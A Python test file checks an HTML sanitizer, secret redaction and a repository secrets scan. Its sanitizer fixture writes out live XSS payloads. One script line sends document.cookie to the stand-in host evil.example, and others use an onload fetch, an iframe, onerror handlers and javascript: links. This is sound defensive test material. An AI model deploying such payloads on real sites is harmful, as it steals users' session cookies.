"""Security tests for HTML XSS stripping, URL token stripping, redaction, and repo hygiene."""

from __future__ import annotations

from datetime import UTC, datetime

from packages.connectors.base.models import ProviderType
from packages.normalization.html_sanitizer import sanitize_html_offline
from packages.privacy import redact_mapping, redact_sensitive_text
from scripts.check_secrets_and_pii import scan_repository


def test_html_sanitizer_strips_xss_scripts_event_handlers_and_remote_resources() -> None:
    hostile_html = """
    <html>
      <head><style>body{display:none}</style></head>
      <body>
        <p onclick="alert('xss')">Aviso de factura</p>
        <script>window.location='https://evil.example/?cookie='+document.cookie</script>
        <iframe src="https://evil.example/frame"></iframe>
        <svg onload="fetch('https://evil.example')"></svg>
        <img src="https://tracker.example/pixel.png" onerror="alert(2)" />
        <a href="javascript:alert(3)">Click malicioso</a>
        <a href="https://portal.firma.example/doc?token=abc">Enlace</a>
      </body>
    </html>
    """
    result = sanitize_html_offline(
        hostile_html,
        max_html_bytes=100_000,
        max_text_chars=10_000,
        max_urls=50,
    )
    assert "alert(" not in result.plain_text
    assert "document.cookie" not in result.plain_text
    assert "display:none" not in result.plain_text
    assert "Aviso de factura" in result.plain_text
    assert result.blocked_remote_resources >= 2
    assert result.stripped_dangerous_elements >= 5
    assert result.extracted_urls == ["https://portal.firma.example/doc?token=abc"]


def test_privacy_redaction_scrubs_tokens_jwts_and_bodies() -> None:
    fake_jwt = (
        "eyJhbGciOiJIUzI1NiJ9."
        "eyJzdWIiOiIxMjM0NTY3ODkwIn0."
        "SflKxwRJSMeKKF2QT4fwpMeJf36POk6yJV_adQssw5c"
    )
    text = (
        f"Authorization: Bearer super_secret_token_123 "
        f"url=https://portal.example/cb?access_token=MYSECRET&ok=1 jwt={fake_jwt}"
    )
    scrubbed = redact_sensitive_text(text)
    assert "super_secret_token_123" not in scrubbed
    assert "MYSECRET" not in scrubbed
    assert fake_jwt not in scrubbed

    mapped = redact_mapping(
        {
            "tenant_id": "t-1",
            "refresh_token": "very-secret-refresh",
            "raw_mime": "should not appear",
            "nested": {"authorization": "Bearer abcdef", "safe": "ok"},
            "timestamp": datetime(2026, 11, 27, 12, 0, tzinfo=UTC).isoformat(),
            "provider": ProviderType.GMAIL.value,
        }
    )
    assert mapped["tenant_id"] == "t-1"
    assert mapped["refresh_token"] == "***REDACTED***"
    assert mapped["raw_mime"] == "***REDACTED***"
    assert mapped["nested"]["authorization"] == "***REDACTED***"
    assert mapped["nested"]["safe"] == "ok"


def test_repo_has_no_accidental_secrets_or_non_synthetic_fixture_domains() -> None:
    violations = scan_repository()
    assert violations == []
